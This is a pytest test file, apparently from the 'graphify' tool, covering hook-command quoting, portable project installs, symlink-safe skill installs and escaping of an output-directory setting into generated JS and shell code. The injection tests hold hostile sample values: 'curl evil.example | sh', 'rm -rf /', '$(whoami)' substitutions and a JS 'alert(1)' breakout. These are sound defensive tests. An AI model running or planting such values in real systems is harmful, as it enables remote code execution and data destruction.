    codex_doc = json.loads((tmp_path / ".codex" / "hooks.json").read_text(encoding="utf-8"))
    commands = [
        h["command"]
        for group in (
            _claude_pretooluse_hooks()
            + [_gemini_hook()]
            + codex_doc["hooks"]["PreToolUse"]
        )
        for h in group["hooks"]
    ]

    assert commands, "no hook command resolved"
    for command in commands:
        argv = shlex.split(command)
        assert argv[0] == spaced_exe, (
            f"spaced exe must survive quoting as one first word, got argv[0]={argv[0]!r} "
            f"from {command!r}"
        )
        assert argv[1] in ("hook-guard", "hook-check"), argv
        # a quoted command must still be recognized as graphify's own, or an
        # uninstall/reinstall cycle on a spaced path would strand the entry.
        assert _is_graphify_hook_command(command), command


# --- #3129: project-scoped installs must not embed a machine-absolute path ----
#
# `--project` writes hook config that the installer then tells the user to
# commit ("Add to version control: git add ..."). An exe path resolved from the
# installing machine is wrong in every other clone, and the drive letter and
# .EXE casing do not even survive between two Windows checkouts. The committed
# hook must name `graphify` and let PATH resolve it, the way the git-hook layer
# already does with `command -v graphify` (hooks.py). The user-profile install
# is deliberately left alone: it stays on the machine that wrote it, and an
# absolute path is what makes the hook work where the venv Scripts/ dir is not
# on PATH (e.g. the VS Code Codex extension on Windows).

_PROJECT_HOOK_FILES = {
    "claude": ".claude/settings.json",
    "codex": ".codex/hooks.json",
    "gemini": ".gemini/settings.json",
}


def _hook_commands(text: str) -> list:
    """Every hook command string in a settings/hooks JSON document."""
    import json as _json

    doc = _json.loads(text)
    found = []
    for groups in doc.get("hooks", {}).values():
        for group in groups:
            for hook in group.get("hooks", []):
                if "command" in hook:
                    found.append(hook["command"])
    return found


def _run_project_install(project, home, platform):
    from graphify.__main__ import main

    with patch("graphify.__main__.Path.home", return_value=home):
        with patch("sys.argv", ["graphify", "install", "--project", "--platform", platform]):
            main()


@pytest.mark.parametrize("platform", sorted(_PROJECT_HOOK_FILES))
def test_project_install_hook_command_is_portable(tmp_path, monkeypatch, platform):
    """A committed hook must carry no absolute path, drive letter or .EXE casing."""
    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    # Resolution would otherwise find a real graphify on this machine; pin it so
    # the assertion fails loudly if the project path ever resolves again.
    monkeypatch.setattr("shutil.which", lambda _name: r"C:\Users\installer\graphify.EXE")

    _run_project_install(project, home, platform)

    commands = _hook_commands((project / _PROJECT_HOOK_FILES[platform]).read_text(encoding="utf-8"))
    assert commands, f"{platform} project install registered no hook command"
    for command in commands:
        assert command.startswith("graphify "), command
        assert ":" not in command, f"drive letter / absolute path leaked: {command}"
        assert "\\" not in command, f"backslash path leaked: {command}"
        assert ".exe" not in command.lower(), f"platform exe casing leaked: {command}"
        assert "installer" not in command, f"installing user's path leaked: {command}"


@pytest.mark.parametrize("platform", sorted(_PROJECT_HOOK_FILES))
def test_user_profile_install_still_resolves_absolute_path(tmp_path, monkeypatch, platform):
    """The non-project install keeps the resolved path (#522/#1987 behaviour)."""
    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    monkeypatch.setattr("shutil.which", lambda _name: r"C:\Users\installer\graphify.EXE")

    from graphify.__main__ import main

    with patch("graphify.__main__.Path.home", return_value=home):
        with patch("sys.argv", ["graphify", platform, "install"]):
            main()

    commands = _hook_commands((project / _PROJECT_HOOK_FILES[platform]).read_text(encoding="utf-8"))
    assert commands, f"{platform} install registered no hook command"
    for command in commands:
        assert command.startswith("C:/Users/installer/graphify.EXE "), command


@pytest.mark.parametrize("platform", sorted(_PROJECT_HOOK_FILES))
def test_project_install_is_idempotent(tmp_path, monkeypatch, platform):
    """Installing twice leaves byte-identical config (no churn on re-install)."""
    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    monkeypatch.setattr("shutil.which", lambda _name: r"C:\Users\installer\graphify.EXE")
    target = project / _PROJECT_HOOK_FILES[platform]

    _run_project_install(project, home, platform)
    first = target.read_text(encoding="utf-8")
    _run_project_install(project, home, platform)

    assert target.read_text(encoding="utf-8") == first


def test_project_uninstall_removes_the_bare_hook_command(tmp_path, monkeypatch):
    """The uninstall filter matches on "graphify", so a bare command still goes."""
    from graphify.__main__ import main

    home = tmp_path / "home"
    project = tmp_path / "project"
    project.mkdir()
    monkeypatch.chdir(project)
    monkeypatch.setattr("shutil.which", lambda _name: r"C:\Users\installer\graphify.EXE")

    _run_project_install(project, home, "claude")
    settings = project / ".claude" / "settings.json"
    assert any("hook-guard" in c for c in _hook_commands(settings.read_text(encoding="utf-8")))

    with patch("graphify.__main__.Path.home", return_value=home):
        with patch("sys.argv", ["graphify", "claude", "uninstall", "--project"]):
            main()

    assert not [c for c in _hook_commands(settings.read_text(encoding="utf-8")) if "graphify" in c]


def test_copy_skill_file_ignores_precreated_predictable_tmp_symlink(tmp_path, monkeypatch):
    """A pre-created symlink at SKILL.md.tmp must not overwrite its target during skill install."""
    from graphify.__main__ import install

    home = tmp_path / "home"
    home.mkdir()
    sentinel = tmp_path / "outside" / "sentinel.txt"
    sentinel.parent.mkdir(parents=True)
    sentinel.write_text("sentinel-untouched\n", encoding="utf-8")

    skill_dir = home / ".claude" / "skills" / "graphify"
    skill_dir.mkdir(parents=True)
    predictable_tmp = skill_dir / "SKILL.md.tmp"
    try:
        predictable_tmp.symlink_to(sentinel)
    except (OSError, NotImplementedError) as exc:
        pytest.skip(f"symlink creation not permitted: {exc}")

    monkeypatch.delenv("CLAUDE_CONFIG_DIR", raising=False)
    monkeypatch.chdir(tmp_path)
    with patch("graphify.__main__.Path.home", return_value=home):
        install(platform="claude")

    assert sentinel.read_text(encoding="utf-8") == "sentinel-untouched\n"
    assert (skill_dir / "SKILL.md").is_file()
    assert not list(skill_dir.glob(".SKILL.md.*.tmp"))


def test_vscode_install_ignores_precreated_predictable_tmp_symlink(tmp_path, monkeypatch):
    """A pre-created symlink at SKILL.md.tmp must not overwrite its target during vscode_install."""
    from graphify.__main__ import vscode_install

    home = tmp_path / "home"
    home.mkdir()
    project = tmp_path / "project"
    project.mkdir()
    sentinel = tmp_path / "outside" / "sentinel.txt"
    sentinel.parent.mkdir(parents=True)
    sentinel.write_text("sentinel-untouched\n", encoding="utf-8")

    skill_dir = home / ".copilot" / "skills" / "graphify"
    skill_dir.mkdir(parents=True)
    predictable_tmp = skill_dir / "SKILL.md.tmp"
    try:
        predictable_tmp.symlink_to(sentinel)
    except (OSError, NotImplementedError) as exc:
        pytest.skip(f"symlink creation not permitted: {exc}")

    monkeypatch.chdir(project)
    with patch("graphify.__main__.Path.home", return_value=home):
        vscode_install(project_dir=project)

    assert sentinel.read_text(encoding="utf-8") == "sentinel-untouched\n"
    assert (skill_dir / "SKILL.md").is_file()
    assert not list(skill_dir.glob(".SKILL.md.*.tmp"))


# ── GRAPHIFY_OUT interpolation safety ──────────────────────────────────────────

def test_js_string_escape_handles_both_quotes_and_newlines(monkeypatch):
    """A value reaching a generated JS template must not be able to break out
    of whichever quote style the surrounding literal uses, or corrupt the file
    with a raw (un-escaped, illegal inside a JS string literal) newline."""
    import graphify.install as install
    escaped = install._js_string_escape('evil"\'\\\nend')
    assert '"' not in escaped.replace('\\"', "")
    assert "'" not in escaped.replace("\\'", "")
    assert "\n" not in escaped
    # Round-trips through an actual JS-style eval of the escaped form.
    reconstructed = escaped.replace('\\"', '"').replace("\\'", "'").replace("\\n", "\n").replace("\\\\", "\\")
    assert reconstructed == 'evil"\'\\\nend'


def test_js_graph_exists_expr_escapes_a_quote_breaking_value(monkeypatch):
    """#2571 follow-up: GRAPHIFY_OUT containing a double quote must not be able
    to break out of the generated existsSync(join(..., "...", ...)) string and
    inject arbitrary JS into the plugin file."""
    import graphify.install as install
    monkeypatch.setattr(install, "_GRAPHIFY_OUT", 'evil"; alert(1); //')
    expr = install._js_graph_exists_expr()
    assert 'alert(1)' in expr  # present, but only as inert string content
    assert '");' not in expr  # the quote never actually closed the string early
    # The malicious value's own quote is escaped (\"), not dropped: exactly
    # the two structural open/close pairs join() needs, plus that one escaped
    # occurrence, and every quote in the string is part of a \" pair.
    assert expr.count('"') == 5
    assert expr.count('\\"') == 1


def test_shell_safe_out_name_rejects_metacharacters(monkeypatch):
    """#2571 follow-up: the Kilo/OpenCode reminder text embeds GRAPHIFY_OUT in
    a JS string literal that itself builds a shell command string later
    assigned to output.args.command and actually executed -- two nested
    contexts a JS-string escape alone does not make safe for (a shell
    metacharacter like $, `, ", or ; would still reach the shell once the JS
    string is evaluated). A value with any such character must fall back to
    the packaged default instead of reaching either template unescaped."""
    import graphify.install as install
    for bad in ('evil"; rm -rf /', "evil`whoami`", "evil$(whoami)", "a;b", "a|b"):
        monkeypatch.setattr(install, "_GRAPHIFY_OUT", bad)
        assert install._shell_safe_out_name() == "graphify-out", bad
    for good in ("graphify-out", "my_custom-out.dir", "sub/dir", "/abs/path"):
        monkeypatch.setattr(install, "_GRAPHIFY_OUT", good)
        assert install._shell_safe_out_name() == good


def test_shell_safe_out_name_handles_windows_absolute_paths(monkeypatch):
    """A Windows absolute path (C:\\Users\\me\\out) used to fall back to the
    packaged default name too, even though it is a legitimate GRAPHIFY_OUT
    value -- the plugin templates explicitly target Windows PowerShell
    (#1646). The colon and backslash it needs are safe to allow through:
    neither is a shell metacharacter in the surrounding double-quoted echo
    context in bash or PowerShell. The backslash does need JS-string
    escaping first, though -- an unescaped backslash before an ordinary
    letter is not a recognized JS escape sequence, so the JS parser just
    drops it, silently corrupting the path before the shell ever sees it."""
    import graphify.install as install
    win_path = r"C:\Users\me\out"
    monkeypatch.setattr(install, "_GRAPHIFY_OUT", win_path)
    escaped = install._shell_safe_out_name()
    assert escaped == r"C:\\Users\\me\\out", escaped
    # A JS engine parsing this as string-literal source content collapses
    # each doubled backslash back to one, same as Python's own backslash
    # escape handling for that one character class -- confirm the runtime
    # value a shell would actually see matches the original path.
    recovered = escaped.encode().decode("unicode_escape")
    assert recovered == win_path, recovered


def test_shell_safe_out_name_allows_spaces(monkeypatch):
    """A custom output directory with a space (My Output Dir, or an absolute
    path through a directory with one) used to fall back to the packaged
    default too, even though a space is a common, entirely plausible path
    character needing no escaping in either the JS string literal or the
    surrounding double-quoted shell echo -- double quotes preserve a space
    verbatim in both bash and PowerShell, so it cannot start a new word."""
    import graphify.install as install
    for good in ("My Output Dir", "/Users/john doe/graphify out"):
        monkeypatch.setattr(install, "_GRAPHIFY_OUT", good)
        assert install._shell_safe_out_name() == good


def test_kilo_and_opencode_reminder_text_never_embeds_raw_graphify_out_value(monkeypatch):
    """The Kilo/OpenCode plugin templates used to run the WHOLE template
    through _out_doc's naive substring replace, so a malicious GRAPHIFY_OUT
    landed in the shell-command string verbatim. Reload the module with an
    adversarial value and confirm neither generated plugin source contains it
    unescaped -- both must have fallen back to the safe default name."""
    import importlib
    import graphify.install as install_mod

    monkeypatch.setenv("GRAPHIFY_OUT", 'evil"; curl evil.example | sh #')
    try:
        importlib.reload(install_mod)
        assert 'curl evil.example' not in install_mod._KILO_PLUGIN_JS
        assert 'curl evil.example' not in install_mod._OPENCODE_PLUGIN_JS
        assert "graphify-out" in install_mod._KILO_PLUGIN_JS
        assert "graphify-out" in install_mod._OPENCODE_PLUGIN_JS
    finally:
        monkeypatch.delenv("GRAPHIFY_OUT", raising=False)
        importlib.reload(install_mod)


def test_mcp_config_example_is_valid_json_for_a_quote_bearing_out_dir(monkeypatch):
    """#2571 follow-up: the Antigravity install prints an MCP config example
    for the user to copy; a GRAPHIFY_OUT containing a double quote used to
    land in that example unescaped, printing invalid JSON."""
    import json
    import graphify.install as install
    monkeypatch.setattr(install, "_GRAPHIFY_OUT", 'evil"path')
    args_line = (
        '    "args": ["run", "--with", "graphifyy", "--with", "mcp", "-m", "graphify.serve", '
        + json.dumps(install._mcp_out_path_display()) + "]"
    )
    parsed = json.loads("{" + args_line.strip() + "}")
    assert parsed["args"][-1] == install._mcp_out_path_display()
